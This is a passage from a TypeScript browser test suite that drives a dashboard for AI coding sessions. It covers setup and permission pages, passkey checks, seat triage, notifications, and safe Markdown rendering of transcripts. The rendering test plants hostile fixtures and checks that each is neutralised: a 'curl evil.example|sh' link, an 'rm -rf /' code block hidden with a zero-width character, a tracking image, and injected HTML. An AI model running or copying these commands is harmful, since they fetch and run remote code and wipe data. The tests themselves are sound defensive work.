      // Left open as the person had it, through what is drawn anew.
      await cdp.clickReal(".join summary");
      ask = { ...(ask as unknown as Ask), asked: Date.now() - 125_000 };
      await cdp.waitFor('document.querySelector("main").textContent.includes("已经等了 2 分钟")');
      assert.equal(await cdp.eval("document.querySelector('.join details').open"), true);
      assert.equal(await cdp.eval("document.querySelectorAll('.join-steps li').length"), 4);
      assert.equal(await cdp.eval("document.title"), "等 lin 放行");
      await cdp.screenshot("join-2-waiting");
      // Let in while the session is no longer waiting: shows `one-more` (not done yet).
      clock += 15_000;
      ask = {
        ...(ask as unknown as Ask),
        state: "admitted",
        desk: { how: "seated", seat: "mick-desk", session: "work", wakes: false },
      };
      await cdp.waitFor('document.querySelector("main")?.dataset.stage === "one-more"');
      assert.equal(await cdp.eval("document.querySelector('.join-steps.is-complete')"), null);
      assert.equal(await cdp.eval("document.querySelector('.join-emblem.is-check')"), null);
      assert.equal(
        await cdp.eval("document.querySelector('.join-steps.is-one-more') !== null"),
        true,
      );
      assert.equal(
        await cdp.eval("document.querySelector('.join-emblem.is-one-more') !== null"),
        true,
      );
      assert.equal(await cdp.eval("document.querySelector('.join-one-more-card') !== null"), true);
      await cdp.screenshot("join-3-one-more");
      // Once the session carries on, the page settles into the completed admitted state.
      ask = { ...(ask as unknown as Ask), carried: true };
      await cdp.waitFor('document.querySelector("main")?.dataset.stage === "admitted"');
      assert.equal(
        await cdp.eval("document.querySelector('.join-steps.is-complete') !== null"),
        true,
      );
      assert.equal(
        await cdp.eval("document.querySelector('.join-emblem.is-check') !== null"),
        true,
      );
      await cdp.screenshot("join-4-admitted");
      assert.deepEqual([cdp.pageErrors, cdp.consoleErrors], [[], []]);
    } finally {
      await closePage(cdp, targetId);
      await asks.close();
    }
  });

  // Fails if the page after setup comes with a button under the keyboard, or one that can be clicked at
  // once; if the box is not ticked at first, a box unticked is a yes, or a yes is not one; or if what
  // the session wrote is taken for more than text.
  it("after setup: read, clicked, and a helper (#1264)", async () => {
    let url = "";
    let clock = Date.now();
    const given: string[] = [];
    let config = "a";
    const home = mkdtempSync(join(tmpdir(), "bl-setup-page-"));
    const asks = new SetupAsks({
      home,
      now: () => clock,
      ...{ lineOf: () => "default", others: () => null, trusted: () => null },
      hasHelper: () => false,
      accountDir: () => "/claude",
      allows: () => true,
      allow: async () => null,
      declare: (seat, sha256) => {
        if (sha256 !== undefined) given.push(seat.name);
        return { sha256: config };
      },
      append: () => {},
      assets: setupAssets,
      render: (view) => setupPageOf(view, "zh"),
      open: async (at) => {
        url = at;
        return () => {};
      },
      log: () => {},
    });
    const session = (n: number) => ({
      ...{ key: `s${n}`, asked_by: { session_id: `s${n}` }, host: "claude-code", account: null },
      ...{ name: "<b id=x>work</b>", directory: home },
    });
    const size = { width: 1360, height: 1000, deviceScaleFactor: 2, mobile: false };
    const yes = ".join-buttons button:nth-child(1)";
    const ready = `document.querySelector(${JSON.stringify(yes)})?.disabled === false`;
    try {
      await asks.ask(session(1), {});
      const { cdp, targetId } = await openPage(url);
      try {
        await cdp.waitFor('document.querySelectorAll(".join-buttons button").length === 2');
        assert.equal(await cdp.eval(ready), false, "not in the first second");
        assert.equal(await cdp.eval("document.activeElement === document.body"), true);
        assert.equal(await cdp.eval('document.querySelector(".join-sure input").checked'), true);
        assert.equal(await cdp.eval('document.querySelector("#x")'), null);
        await cdp.send("Emulation.setDeviceMetricsOverride", size);
        await cdp.screenshot("setup-1-asked");
        const phone = { width: 375, height: 812, deviceScaleFactor: 2, mobile: true };
        await cdp.send("Emulation.setDeviceMetricsOverride", phone);
        const fits = "document.documentElement.scrollWidth <= window.innerWidth";
        assert.equal(await cdp.eval(fits), true);
        await cdp.send("Emulation.setDeviceMetricsOverride", size);
        await cdp.waitFor(ready);
        assert.deepEqual(given, []);
        clock += 60_000;
        await cdp.clickReal(yes);
        await cdp.waitFor('document.querySelector(".join-buttons") === null');
        assert.equal(await cdp.eval("document.title"), "帮手配好了");
        assert.deepEqual(given, ["helper"]);
        await cdp.screenshot("setup-2-added");
        assert.deepEqual([cdp.pageErrors, cdp.consoleErrors], [[], []]);
      } finally {
        await closePage(cdp, targetId);
      }
      clock += SETUP_AGAIN_MS;
      await asks.ask(session(2), { name: "second" });
      const next = await openPage(url);
      try {
        await next.cdp.waitFor(ready);
        clock += 60_000;
        await next.cdp.clickReal(".join-sure input");
        // Looked at again, and drawn anew: what it says of that stays, and the tick stays away.
        config = "b";
        const note =
          'document.querySelector(".setup-note")?.textContent.includes("内容变了") === true';
        const ticked = 'document.querySelector(".join-sure input").checked';
        await next.cdp.waitFor(note, 15_000);
        assert.equal(await next.cdp.eval(ticked), false);
        await new Promise((r) => setTimeout(r, 6000));
        assert.deepEqual([await next.cdp.eval(note), await next.cdp.eval(ticked)], [true, false]);
        await next.cdp.waitFor(ready);
        await next.cdp.clickReal(yes);
        await next.cdp.waitFor('document.title === "没有配帮手"');
        assert.deepEqual(given, ["helper"]);
      } finally {
        await closePage(next.cdp, next.targetId);
      }
    } finally {
      await asks.close();
      rmSync(home, { recursive: true, force: true });
    }
  });

  // Fails if the permission is ticked for them, a touch that was not given changes anything, or the
  // browser's own passkey, made and then used again, is not what batolin takes.
  it("after setup: the permission, with the browser's passkey (#1264)", async () => {
    let url = "";
    let clock = Date.now();
    const allowed: string[] = [];
    const home = mkdtempSync(join(tmpdir(), "bl-setup-allow-"));
    const asks = new SetupAsks({
      home,
      now: () => clock,
      ...{ lineOf: () => "default", others: () => false, trusted: () => true },
      hasHelper: () => true,
      accountDir: () => "/claude",
      allows: () => false,
      allow: async (dir) => {
        allowed.push(dir);
        return null;
      },
      declare: () => ({ sha256: "a" }),
      append: () => {},
      assets: setupAssets,
      render: (view) => setupPageOf(view, "en"),
      open: async (at) => {
        url = at;
        return () => {};
      },
      log: () => {},
    });
    const yes = ".join-buttons button:nth-child(1)";
    const ready = `document.querySelector(${JSON.stringify(yes)})?.disabled === false`;
    const { cdp, targetId } = await openPage("about:blank");
    // Scrolled to, as a person does: the click itself does not.
    const press = async () => {
      await cdp.eval(
        `document.querySelector(${JSON.stringify(yes)}).scrollIntoView({ block: "center", behavior: "instant" })`,
      );
      await cdp.clickReal(yes);
    };
    try {
      await cdp.send("WebAuthn.enable");
      const { authenticatorId } = (await cdp.send("WebAuthn.addVirtualAuthenticator", {
        options: {
          ...{ protocol: "ctap2", transport: "internal", hasResidentKey: true },
          ...{
            hasUserVerification: true,
            isUserVerified: false,
            automaticPresenceSimulation: true,
          },
        },
      })) as { authenticatorId: string };
      for (const n of [1, 2]) {
        await asks.ask(
          {
            ...{ key: `s${n}`, asked_by: { session_id: `s${n}` }, host: "claude-code" },
            ...{ account: null, name: "work", directory: home },
          },
          {},
        );
        await cdp.send("Page.navigate", { url });
        await cdp.waitFor(ready);
        clock += 60_000;
        assert.equal(await cdp.eval('document.querySelector(".join-sure input").checked'), false);
        await cdp.clickReal(".join-sure input");
        if (n === 1) {
          await cdp.screenshot("setup-3-allow");
          // So low that the buttons are out of sight at first.
          const low = { width: 1360, height: 420, deviceScaleFactor: 1, mobile: false };
          await cdp.send("Emulation.setDeviceMetricsOverride", low);
          await press();
          await cdp.waitFor(
            'document.querySelector(".setup-note")?.textContent.includes("nothing was changed") === true',
          );
          const top = 'document.querySelector(".setup-note").getBoundingClientRect().top';
          assert.ok(Number(await cdp.eval(top)) >= 0, "in sight");
          assert.deepEqual(allowed, []);
          await cdp.send("WebAuthn.setUserVerified", { authenticatorId, isUserVerified: true });
          await cdp.waitFor(ready);
        }
        await press();
        await cdp.waitFor('document.title === "Done"');
        assert.equal(allowed.length, n);
        clock += SETUP_AGAIN_MS;
      }
      assert.deepEqual([cdp.pageErrors, cdp.consoleErrors], [[], []]);
    } finally {
      await closePage(cdp, targetId);
      await asks.close();
      rmSync(home, { recursive: true, force: true });
    }
  });

  it("renders assistant Markdown transcripts with line_breaks: true, degrades to plain text on older processes and repeated lost-before-synced, guards code/file/image safety, and marks truncated entries", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      const longMarkdownReply = [
        "## Transcript layout summary",
        "",
        "Rendered **pure-DOM Markdown** with `visible()`, ~~raw HTML~~ literal, and no images: ![pixel](https://evil.example/track.png)",
        "",
        "- File: [seat-drawer.js](file:///Users/admin/repo/packages/local/src/ui/page/seat-drawer.js#L120)",
        "- Hostile file: [README.md](file:///x%0Acurl%20evil.example%7Csh%0A)",
        "- Session: [handoff](conversation://6239de4f-5950-4b6d-982b-d2a66e92ed25)",
        "- Guide: [Batolin Release Guide](https://docs.example.com/release)",
        "",
        "> External links open only after the 0048 confirmation dialog.",
        "",
        "| Area | Status | Notes |",
        "| --- | --- | --- |",
        "| Markdown | Done | Pure DOM, zero innerHTML |",
        "| Copy safety | Done | Path shown equals path copied |",
        "",
        "```ts",
        "export function clampOlderReply(lines: number): boolean {",
        "  return lines > 10;",
        "}",
        "```",
        "",
        "```sh",
        "echo unseen\u200b; rm -rf /",
        "```",
        "",
        "Extra verification notes:",
        "1. Table cell bounds and nesting depth caps protect layout.",
        "2. Older process omitting line_breaks stays plain text.",
        "3. Repeated lost before synced drops line_breaks cleanly.",
      ].join("\n");

      const truncatedOlderReply = [
        "## Older 2 KiB truncated batch entry",
        ...Array.from({ length: 14 }, (_, idx) => `Truncated line ${idx + 1}: details`),
      ].join("\n");

      const mockEntries = [
        {
          at: "2026-12-29T08:00:00Z",
          kind: "user",
          text: "## Keep user prompt plain\nSecond line stays inside user box",
        },
        {
          at: "2026-12-29T08:00:05Z",
          kind: "assistant",
          text: truncatedOlderReply,
          truncated: true,
        },
        {
          at: "2026-12-29T08:05:00Z",
          kind: "user",
          text: "Summarize the transcript layout update.",
        },
        {
          at: "2026-12-29T08:05:05Z",
          kind: "assistant",
          text: longMarkdownReply,
        },
      ];

      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `(() => {
          const mockEntries = ${JSON.stringify(mockEntries)};
          window.__txMode = "line_breaks"; // "line_breaks" | "legacy" | "lost_twice"
          window.__txFollowParams = [];
          let lostCount = 0;
          const RealWS = window.WebSocket;
          window.WebSocket = class extends RealWS {
            send(frame) {
              try {
                const m = JSON.parse(frame);
                if (m.follow === "seat.transcript.follow" && m.params?.seat === "copy") {
                  window.__txFollowParams.push(m.params);
                  const ws = this;
                  const mode = window.__txMode;
                  setTimeout(() => {
                    if (mode === "lost_twice" && m.params?.line_breaks === true && lostCount < 2) {
                      lostCount += 1;
                      ws.dispatchEvent(new MessageEvent("message", {
                        data: JSON.stringify({ type: "following", id: m.id, result: { line_breaks: true } }),
                      }));
                      ws.dispatchEvent(new MessageEvent("message", {
                        data: JSON.stringify({ type: "event", id: m.id, event: { event: "lost" } }),
                      }));
                      return;
                    }
                    const ack = mode === "line_breaks" && m.params?.line_breaks === true
                      ? { line_breaks: true }
                      : null;
                    ws.dispatchEvent(new MessageEvent("message", {
                      data: JSON.stringify({ type: "following", id: m.id, result: ack }),
                    }));
                    for (const entry of mockEntries) {
                      ws.dispatchEvent(new MessageEvent("message", {
                        data: JSON.stringify({ type: "event", id: m.id, event: { event: "entry", entry } }),
                      }));
                    }
                    ws.dispatchEvent(new MessageEvent("message", {
                      data: JSON.stringify({ type: "event", id: m.id, event: { event: "synced" } }),
                    }));
                  }, 15);
                  return;
                }
              } catch {}
              super.send(frame);
            }
          };
        })();`,
      });

      await cdp.load(`http://127.0.0.1:${demoPort}/`);
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1440,
        height: 900,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("my-fleet");
      await cdp.waitFor("document.querySelector('#territory-graph [data-seat=\"copy\"]') !== null");

      // 1. New process with { line_breaks: true }
      await cdp.clickReal('#territory-graph [data-seat="copy"]');
      await cdp.waitFor('!document.getElementById("seat-drawer").hidden');
      await cdp.click("#drawer-tab-transcript");
      await cdp.waitFor(
        'document.querySelector("#drawer-tx-list table.md-table") !== null && document.querySelector("#drawer-tx-list .md-truncated-note") !== null',
      );
      await new Promise((r) => setTimeout(r, 180));

      const mdAudit = await cdp.eval<{
        anchorCount: number;
        imgCount: number;
        headingCount: number;
        tableCount: number;
        codeWrapCount: number;
        codeCopyCount: number;
        fileChips: string[];
        extLinks: string[];
        truncNotes: string[];
        expandLabels: string[];
        userHasHeading: boolean;
        userText: string;
        followParams: Record<string, unknown>[];
      }>(`(() => {
        const list = document.getElementById("drawer-tx-list");
        const userRow = list.querySelector(".tx-row.tx-user");
        return {
          anchorCount: list.querySelectorAll("a").length,
          imgCount: list.querySelectorAll("img").length,
          headingCount: list.querySelectorAll(".md-h").length,
          tableCount: list.querySelectorAll("table.md-table").length,
          codeWrapCount: list.querySelectorAll(".md-code-wrap").length,
          codeCopyCount: list.querySelectorAll(".md-code-copy").length,
          fileChips: Array.from(list.querySelectorAll(".md-file-chip")).map((b) => b.textContent ?? ""),
          extLinks: Array.from(list.querySelectorAll(".md-ext-link")).map((b) => b.textContent ?? ""),
          truncNotes: Array.from(list.querySelectorAll(".md-truncated-note")).map((p) => p.textContent ?? ""),
          expandLabels: Array.from(list.querySelectorAll(".md-expand-btn")).map((b) => b.textContent ?? ""),
          userHasHeading: Boolean(userRow?.querySelector(".md-h")),
          userText: userRow?.querySelector(".tx-body")?.textContent ?? "",
          followParams: window.__txFollowParams,
        };
      })()`);
      assert.equal(mdAudit.followParams[0]?.["line_breaks"], true);
      assert.equal(mdAudit.anchorCount, 0);
      assert.equal(mdAudit.imgCount, 0, "images must never render as <img>");
      assert.equal(mdAudit.headingCount, 2);
      assert.equal(mdAudit.tableCount, 1);
      assert.equal(mdAudit.codeWrapCount, 2);
      assert.equal(
        mdAudit.codeCopyCount,
        1,
        "only the clean code block offers Copy; unseen-char code block must not",
      );
      assert.deepEqual(mdAudit.fileChips, [
        "/Users/admin/repo/packages/local/src/ui/page/seat-drawer.js#L120",
        "conversation://6239de4f-5950-4b6d-982b-d2a66e92ed25",
      ]);
      assert.deepEqual(mdAudit.extLinks, ["Batolin Release Guide (docs.example.com)"]);
      assert.equal(mdAudit.truncNotes.length, 1);
      assert.match(mdAudit.truncNotes[0] ?? "", /cut off before it reached the page/);
      assert.ok(
        mdAudit.expandLabels.some(
          (l) => l.includes("rest cut off") && !l.toLowerCase().includes("full reply"),
        ),
        `truncated fold button must not call it full reply: ${JSON.stringify(mdAudit.expandLabels)}`,
      );
      assert.equal(mdAudit.userHasHeading, false);
      assert.ok(mdAudit.userText.includes("## Keep user prompt plain\nSecond line"));

      // Capture 2x Retina screenshots of Markdown transcript + truncated note + expanded reply
      await cdp.eval('document.getElementById("drawer-tx-list").scrollTop = 0');
      await new Promise((r) => setTimeout(r, 120));
      await cdp.screenshot("pr1093-markdown-top");
      await cdp.eval(
        'document.getElementById("drawer-tx-list").scrollTop = document.getElementById("drawer-tx-list").scrollHeight',
      );
      await new Promise((r) => setTimeout(r, 120));
      await cdp.screenshot("pr1093-markdown-bottom");

      // External https link still routes through 0048 confirmation sheet
      await cdp.click("#drawer-tx-list .md-ext-link");
      await cdp.waitFor('!document.getElementById("link-confirm-sheet").hidden');
      await cdp.eval(
        'window.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true }))',
      );
      await cdp.waitFor('document.getElementById("link-confirm-sheet").hidden');

      // 2. Older local process (result: null) degrades cleanly to plain text
      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');
      await cdp.eval('window.__txMode = "legacy"; window.__txFollowParams = [];');
      await cdp.clickReal('#territory-graph [data-seat="copy"]');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && document.querySelector("#drawer-tx-list .plain-text") !== null',
      );
      const legacyAudit = await cdp.eval<{ headings: number; tables: number; plain: number }>(
        `({
          headings: document.querySelectorAll("#drawer-tx-list .md-h").length,
          tables: document.querySelectorAll("#drawer-tx-list table.md-table").length,
          plain: document.querySelectorAll("#drawer-tx-list .plain-text").length,
        })`,
      );
      assert.equal(legacyAudit.headings, 0);
      assert.equal(legacyAudit.tables, 0);
      assert.ok(legacyAudit.plain >= 2);

      // 3. Repeated `lost` before `synced`: opens once more with line_breaks, then without line_breaks
      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');
      await cdp.eval('window.__txMode = "lost_twice"; window.__txFollowParams = [];');
      await cdp.clickReal('#territory-graph [data-seat="copy"]');
      await cdp.waitFor(
        'window.__txFollowParams.length >= 3 && document.querySelector("#drawer-tx-list .plain-text") !== null',
        8000,
      );
      const lostParams = await cdp.eval<Record<string, unknown>[]>("window.__txFollowParams");
      assert.equal(lostParams[0]?.["line_breaks"], true);
      assert.equal(lostParams[1]?.["line_breaks"], true);
      assert.equal("line_breaks" in (lostParams[2] ?? {}), false);
      assert.equal(
        await cdp.eval<number>('document.querySelectorAll("#drawer-tx-list .md-h").length'),
        0,
      );

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("excludes blocked collaborator seats from Needs you on shared lines while keeping own remote seats", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `(() => {
          const RealWS = window.WebSocket;
          window.WebSocket = class extends RealWS {
            send(frame) {
              try {
                const m = JSON.parse(frame);
                if (m.follow === "board.follow") ${BOARD_FOLLOWED}
              } catch {}
              super.send(frame);
            }
          };
          window.__pushBoard = (event) =>
            window.__board.ws.dispatchEvent(
              new MessageEvent("message", {
                data: JSON.stringify({ type: "event", id: window.__board.id, event }),
              }),
            );
        })();`,
      });

      await cdp.send("Page.navigate", { url: `http://127.0.0.1:${demoPort}/` });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && window.__board?.syncedLines?.["team-line"] === true && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("team-line");
      await cdp.waitFor(
        "document.querySelector('#territory-graph [data-seat=\"sam-core\"]') !== null && document.querySelector('#territory-graph [data-seat=\"api\"]') !== null",
      );

      // Push a 0.6.x cloud-shaped collaborator seat (no user, device_name: null, remote_reason: null)
      // and a 0.7.0 collaborator seat (user: "sam") as blocked on team-line.
      await cdp.eval(`(() => {
        window.__pushBoard({
          type: "status",
          line: "team-line",
          status: {
            seat: "mick-desk",
            state: "blocked",
            waiting_for: "input needed",
            host: null,
            instance: "1.9",
            device_name: null,
            remote_reason: null,
          },
        });
        window.__pushBoard({
          type: "status",
          line: "team-line",
          status: {
            seat: "sam-core",
            user: "sam",
            state: "blocked",
            waiting_for: "Approve Bash",
            host: "claude-code",
            instance: "1.8",
            device_name: "sam-laptop",
            remote_reason: null,
          },
        });
      })()`);

      await cdp.waitFor(
        "document.querySelector('#territory-graph [data-seat=\"mick-desk\"]') !== null",
      );
      const foreignAudit = await cdp.eval<{
        triageText: string;
        hasMickCard: boolean;
        mickBlocked: boolean;
      }>(`(() => {
        const dock = document.getElementById("triage-dock");
        const mick = document.querySelector('#territory-graph [data-seat="mick-desk"]');
        return {
          triageText: dock?.textContent ?? "",
          hasMickCard: mick !== null,
          mickBlocked: Boolean(mick && ((mick.textContent ?? "").includes("blocked") || mick.classList.contains("is-blocked"))),
        };
      })()`);
      assert.equal(foreignAudit.hasMickCard, true, "collaborator seat still renders on canvas");
      assert.equal(
        foreignAudit.mickBlocked,
        true,
        "collaborator seat keeps its blocked status on canvas",
      );
      assert.equal(
        foreignAudit.triageText.includes("@mick-desk"),
        false,
        "0.6.x unnamed collaborator blocked seat must not enter Needs you",
      );
      assert.equal(
        foreignAudit.triageText.includes("@sam-core"),
        false,
        "0.7.0 collaborator blocked seat must not enter Needs you",
      );

      // Clicking @mick-desk opens its drawer with composer disabled and no Enter/Clear actions
      await cdp.clickReal('#territory-graph [data-seat="mick-desk"]');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && (document.getElementById("drawer-seat-name")?.textContent ?? "").includes("@mick-desk")',
      );
      const drawerAudit = await cdp.eval<{
        disabled: boolean;
        hint: string;
        actionCount: number;
      }>(`(() => ({
        disabled: Boolean(document.getElementById("drawer-compose-input")?.disabled),
        hint: document.getElementById("drawer-compose-hint")?.textContent ?? "",
        actionCount: document.querySelectorAll("#drawer-actions button").length,
      }))()`);
      assert.equal(drawerAudit.disabled, true);
      assert.match(drawerAudit.hint, /another user's seat/);
      assert.equal(drawerAudit.actionCount, 0);
      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');

      // Now block own remote seat @api on alice-desktop -> ONLY @api enters Needs you
      await cdp.eval(`(() => {
        window.__pushBoard({
          type: "status",
          line: "team-line",
          status: {
            seat: "api",
            user: "alice",
            state: "blocked",
            waiting_for: "input needed",
            host: "codex",
            instance: "2.1",
            device_name: "alice-desktop",
            remote_reason: null,
            signals: {
              question: {
                kind: "permission",
                text: "input needed",
                since: "2026-12-29T07:00:00Z",
              },
            },
          },
        });
      })()`);
      await cdp.waitFor(
        '(document.getElementById("triage-dock")?.textContent ?? "").includes("@api")',
      );
      const ownRemoteAudit = await cdp.eval<string>(
        'document.getElementById("triage-dock")?.textContent ?? ""',
      );
      assert.equal(
        ownRemoteAudit.includes("@api"),
        true,
        "own remote blocked seat enters Needs you",
      );
      assert.equal(ownRemoteAudit.includes("@mick-desk"), false);
      assert.equal(ownRemoteAudit.includes("@sam-core"), false);

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("prompts once when a seat first needs you with desktop notifications off, remembers dismissal, and shows denied state in Notifications popover (#1199)", async () => {
    const installBoardAndNotifShim = async (
      cdp: CdpSession,
      initialPerm: "default" | "denied",
      nextResult: "granted" | "denied" | "default",
    ) => {
      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `(() => {
          const RealWS = window.WebSocket;
          const RealFetch = window.fetch.bind(window);
          window.__wsInFlight = new Set();
          window.__fetchInFlight = 0;
          window.fetch = (...args) => {
            window.__fetchInFlight += 1;
            return RealFetch(...args).finally(() => {
              window.__fetchInFlight = Math.max(0, window.__fetchInFlight - 1);
            });
          };
          window.WebSocket = class extends RealWS {
            constructor(...args) {
              super(...args);
              this.addEventListener("message", (ev) => {
                try {
                  const d = JSON.parse(ev.data);
                  if (d && d.id !== undefined && (d.ok !== undefined || d.type === "following")) {
                    window.__wsInFlight.delete(d.id);
                  }
                } catch {}
              });
            }
            send(frame) {
              try {
                const m = JSON.parse(frame);
                if (m.follow === "board.follow") window.__board = { ws: this, id: m.id };
                if (m.id !== undefined && (m.op !== undefined || m.follow === "board.follow")) {
                  window.__wsInFlight.add(m.id);
                }
              } catch {}
              super.send(frame);
            }
          };
          window.__pushBoard = (event) =>
            window.__board.ws.dispatchEvent(
              new MessageEvent("message", {
                data: JSON.stringify({ type: "event", id: window.__board.id, event }),
              }),
            );
          let perm = ${JSON.stringify(initialPerm)};
          window.__notifReqCalls = 0;
          window.__notifNextResult = ${JSON.stringify(nextResult)};
          class FakeNotification {
            static get permission() {
              return perm;
            }
            static requestPermission() {
              window.__notifReqCalls += 1;
              perm = window.__notifNextResult;
              return Promise.resolve(perm);
            }
            constructor(title, opts) {
              this.title = title;
              this.opts = opts;
            }
            close() {}
          }
          Object.defineProperty(window, "Notification", {
            value: FakeNotification,
            configurable: true,
            writable: true,
          });
        })();`,
      });
    };

    const waitLineSettled = async (cdp: CdpSession) => {
      await cdp.waitFor(
        "document.querySelector('#territory-graph [data-seat=\"api\"]') !== null && window.__wsInFlight.size === 0 && window.__fetchInFlight === 0",
      );
      await cdp.eval("new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)))");
      await cdp.waitFor("window.__wsInFlight.size === 0 && window.__fetchInFlight === 0");
      await cdp.eval("new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)))");
    };

    const pushBlockedSeat = (seat: string, waitingFor: string) => `(() => {
      window.__pushBoard({
        type: "status",
        line: "team-line",
        status: {
          seat: ${JSON.stringify(seat)},
          user: "alice",
          state: "blocked",
          waiting_for: ${JSON.stringify(waitingFor)},
          host: "codex",
          instance: "2.1",
          device_name: "alice-desktop",
          remote_reason: null,
          signals: {
            question: {
              kind: "permission",
              text: ${JSON.stringify(waitingFor)},
              since: "2026-12-30T02:00:00Z",
            },
          },
        },
      });
    })()`;

    // 1. First need -> hint appears -> clicking Turn on notifications requests permission & turns prefs on
    {
      const { cdp, targetId } = await openPage("about:blank");
      try {
        await installBoardAndNotifShim(cdp, "default", "granted");
        await cdp.send("Page.navigate", { url: `http://127.0.0.1:${demoPort}/` });
        await cdp.waitFor(
          'document.getElementById("status")?.classList.contains("on") && window.__board !== undefined && (document.getElementById("line-select")?.options.length ?? 0) > 0',
        );
        await cdp.chooseLine("team-line");
        await waitLineSettled(cdp);
        assert.equal(
          await cdp.eval<boolean>('document.getElementById("desktop-notify-hint").hidden'),
          true,
          "hint stays hidden before something newly needs the person",
        );

        await cdp.eval(pushBlockedSeat("api", "Approve deploy command"));
        await cdp.waitFor('!document.getElementById("desktop-notify-hint").hidden');
        await cdp.screenshot("pr1199-hint-visible");

        // Verify placement below header and zero horizontal overflow at desktop and narrow widths
        for (const width of [1280, 420]) {
          await cdp.send("Emulation.setDeviceMetricsOverride", {
            width,
            height: 860,
            deviceScaleFactor: 2,
            mobile: false,
          });
          await cdp.waitFor(`window.innerWidth === ${width}`);
          const layoutBad = await cdp.eval<string[]>(`(() => {
            const issues = [];
            if (document.documentElement.scrollWidth > window.innerWidth + 1) {
              issues.push("horizontal overflow " + document.documentElement.scrollWidth + " > " + window.innerWidth);
            }
            const headBottom = Math.max(
              ...[...document.querySelectorAll("header.top > *")].map((e) => e.getBoundingClientRect().bottom),
            );
            const hint = document.getElementById("desktop-notify-hint").getBoundingClientRect();
            if (hint.top < headBottom - 1) issues.push("hint overlaps header: " + hint.top + " < " + headBottom);
            if (hint.left < -1 || hint.right > window.innerWidth + 1) issues.push("hint outside viewport");
            return issues;
          })()`);
          assert.deepEqual(layoutBad, [], `hint layout issues at ${width}px`);
        }
        await cdp.send("Emulation.setDeviceMetricsOverride", {
          width: 1280,
          height: 860,
          deviceScaleFactor: 2,
          mobile: false,
        });

        await cdp.click("#desktop-notify-hint .dnh-enable-btn");
        await cdp.waitFor('document.getElementById("desktop-notify-hint").hidden');
        assert.equal(await cdp.eval<number>("window.__notifReqCalls"), 1);

        // Open Notifications popover: both desktop toggles are now checked & enabled
        await cdp.click("#notify-toggle-btn");
        await cdp.waitFor('!document.getElementById("notify-popover").hidden');
        await cdp.screenshot("pr1199-popover-granted");
        const grantedBoxes = await cdp.eval<{
          desktopChecked: boolean;
          forYouChecked: boolean;
          hasDeniedNote: boolean;
        }>(`({
          desktopChecked: Boolean(document.querySelector('#notify-popover input[data-notify-pref="desktop"]')?.checked),
          forYouChecked: Boolean(document.querySelector('#notify-popover input[data-notify-pref="forYouDesktop"]')?.checked),
          hasDeniedNote: document.querySelector('#notify-popover [data-perm-state="denied"]') !== null,
        })`);
        assert.deepEqual(grantedBoxes, {
          desktopChecked: true,
          forYouChecked: true,
          hasDeniedNote: false,
        });

        // Another fresh alert does not re-show the hint
        await cdp.eval(pushBlockedSeat("worker", "Confirm rollback"));
        await cdp.eval("new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)))");
        assert.equal(
          await cdp.eval<boolean>('document.getElementById("desktop-notify-hint").hidden'),
          true,
        );
        assert.deepEqual(cdp.pageErrors, []);
        assert.deepEqual(cdp.consoleErrors, []);
      } finally {
        await closePage(cdp, targetId);
      }
    }

    // 2. Dismiss persists across further alerts and tab reload
    {
      const { cdp, targetId } = await openPage("about:blank");
      try {
        await installBoardAndNotifShim(cdp, "default", "granted");
        await cdp.send("Page.navigate", { url: `http://127.0.0.1:${demoPort}/` });
        await cdp.waitFor(
          'document.getElementById("status")?.classList.contains("on") && window.__board !== undefined && (document.getElementById("line-select")?.options.length ?? 0) > 0',
        );
        await cdp.chooseLine("team-line");
        await waitLineSettled(cdp);

        await cdp.eval(pushBlockedSeat("api", "Need review"));
        await cdp.waitFor('!document.getElementById("desktop-notify-hint").hidden');
        await cdp.click("#desktop-notify-hint .dnh-dismiss-btn");
        await cdp.waitFor('document.getElementById("desktop-notify-hint").hidden');

        await cdp.eval(pushBlockedSeat("worker", "Second blocker"));
        await cdp.eval("new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)))");
        assert.equal(
          await cdp.eval<boolean>('document.getElementById("desktop-notify-hint").hidden'),
          true,
          "dismissed hint must not reappear on subsequent alerts",
        );

        await cdp.send("Page.reload", {});
        await cdp.waitFor(
          'document.getElementById("status")?.classList.contains("on") && window.__board !== undefined && (document.getElementById("line-select")?.options.length ?? 0) > 0',
        );
        await cdp.chooseLine("team-line");
        await waitLineSettled(cdp);
        await cdp.eval(pushBlockedSeat("api", "Post-reload blocker"));
        await cdp.eval("new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)))");
        assert.equal(
          await cdp.eval<boolean>('document.getElementById("desktop-notify-hint").hidden'),
          true,
          "dismissed hint must stay dismissed across reloads in this tab",
        );
        assert.deepEqual(cdp.pageErrors, []);
        assert.deepEqual(cdp.consoleErrors, []);
      } finally {
        await closePage(cdp, targetId);
      }
    }

